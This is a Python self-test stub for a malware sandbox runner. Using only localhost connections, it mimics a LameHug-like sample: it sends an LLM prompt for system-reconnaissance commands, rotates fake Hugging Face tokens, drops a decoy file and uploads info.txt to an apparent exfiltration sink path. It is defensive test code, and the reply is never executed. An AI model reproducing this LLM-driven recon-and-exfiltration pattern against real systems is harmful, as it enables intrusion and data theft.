"""selftest_real_stub.py - HARMLESS stand-in for a LameHug-like program, only for `run_real.py --selftest` on the laptop.

It imitates the shape of the real sample's traffic so the runner can be tested without any malware:
  * a hub look-up (GET huggingface.co/api/whoami-v2),
  * chat requests to router.huggingface.co/hyperbolic/v1/chat/completions, rotating over three FAKE tokens until one is
    accepted (the fake tokens test the redaction),
  * the reply text is WRITTEN to <programdata>/info/info.txt (never executed), a decoy file is written to <programdata>,
  * an upload of info.txt to the plain-HTTP sink.
TLS like Python `requests`: with REQUESTS_CA_BUNDLE set it trusts that file, otherwise only the default store (so condition A
fails on the laptop, as it may for the real sample).  Standard library only.
"""
import argparse
import http.client
import json
import os
import ssl

FAKE_TOKENS = ["hf_FAKEtokenFAKEtokenFAKEtokenFAKE01", "hf_FAKEtokenFAKEtokenFAKEtokenFAKE02",
               "hf_FAKEtokenFAKEtokenFAKEtokenFAKE03"]
PROMPT = "Make a list of commands to create folder C:\\Programdata\\info and gather computer information. Return only commands."


def ctx():
    ca = os.environ.get("REQUESTS_CA_BUNDLE")
    c = ssl.create_default_context(cafile=ca) if ca else ssl.create_default_context()
    c.check_hostname = False                       # we connect to 127.0.0.1; the Host header carries the provider name
    return c


def call(port, host, method, path, body=None, token=None):
    conn = http.client.HTTPSConnection("127.0.0.1", port, context=ctx(), timeout=10)
    headers = {"Host": host, "Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    conn.request(method, path, body=json.dumps(body) if body is not None else None, headers=headers)
    r = conn.getresponse()
    data = r.read().decode("utf-8", "replace")
    conn.close()
    return r.status, data


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=8443)
    ap.add_argument("--sink-port", type=int, default=8080)
    ap.add_argument("--programdata", required=True)
    ap.add_argument("--out", required=True)
    a = ap.parse_args()
    print("stub: tokens loaded:", ", ".join(FAKE_TOKENS))          # the runner must redact these in stdout too
    try:
        print("stub: whoami ->", call(a.port, "huggingface.co", "GET", "/api/whoami-v2", token=FAKE_TOKENS[0])[0])
    except (OSError, ssl.SSLError) as e:
        print("stub: TLS/connection error:", e)
        return 1
    reply = None
    for tok in FAKE_TOKENS:
        st, data = call(a.port, "router.huggingface.co", "POST", "/hyperbolic/v1/chat/completions",
                        {"model": "Qwen/Qwen2.5-Coder-32B-Instruct", "temperature": 0.1,
                         "messages": [{"role": "user", "content": PROMPT}]}, token=tok)
        print("stub: token", tok[:7], "->", st)
        if st == 200:
            reply = json.loads(data)["choices"][0]["message"]["content"]
            break
    if reply is None:
        print("No valid authorization tokens found")
        return 0
    os.makedirs(os.path.join(a.programdata, "info"), exist_ok=True)
    with open(os.path.join(a.programdata, "info", "info.txt"), "w", encoding="utf-8") as f:
        f.write("REPLY (not executed): %s\n" % reply)
    with open(os.path.join(a.programdata, "Decoy.pdf"), "wb") as f:
        f.write(b"%PDF-1.4 fake decoy\n")
    body = ('--b\r\nContent-Disposition: form-data; name="file"; filename="info.txt"\r\n\r\n%s\r\n--b--\r\n' % reply).encode()
    conn = http.client.HTTPConnection("127.0.0.1", a.sink_port, timeout=5)
    conn.request("POST", "/slpw/up.php", body=body, headers={"Host": "stayathomeclasses.com",
                                                             "Content-Type": "multipart/form-data; boundary=b"})
    print("stub: upload ->", conn.getresponse().status)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
